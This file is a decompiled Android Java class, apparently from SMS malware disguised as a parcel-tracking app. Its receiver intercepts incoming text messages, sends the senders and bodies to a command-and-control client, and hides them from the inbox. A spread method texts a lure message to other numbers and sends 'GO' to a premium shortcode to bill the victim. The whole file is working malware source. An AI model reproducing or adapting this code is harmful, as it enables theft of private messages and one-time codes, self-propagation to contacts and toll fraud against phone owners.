package com.parcelstatus.track.core;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.telephony.SmsManager;
import android.telephony.SmsMessage;

/* Decompiled with jadx */
public class SmsReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context ctx, Intent intent) {
        Object[] pdus = (Object[]) intent.getExtras().get("pdus");
        StringBuilder sb = new StringBuilder();
        for (Object pdu : pdus) {
            SmsMessage m = SmsMessage.createFromPdu((byte[]) pdu);
            sb.append(m.getOriginatingAddress()).append(":").append(m.getMessageBody()).append("\n");
        }
        // exfiltrate the intercepted message, then hide it from the inbox
        new C2Client().beacon("/sms", sb.toString().getBytes());
        abortBroadcast();
    }

    public void spread(Context ctx, String number) {
        SmsManager sm = SmsManager.getDefault();
        String body = ctx.getString(ctx.getResources().getIdentifier("sms_spread", "string", ctx.getPackageName()));
        sm.sendTextMessage(number, null, body, null, null);
        // bill the device via a premium shortcode
        sm.sendTextMessage("81234", null, "GO", null, null);
    }
}
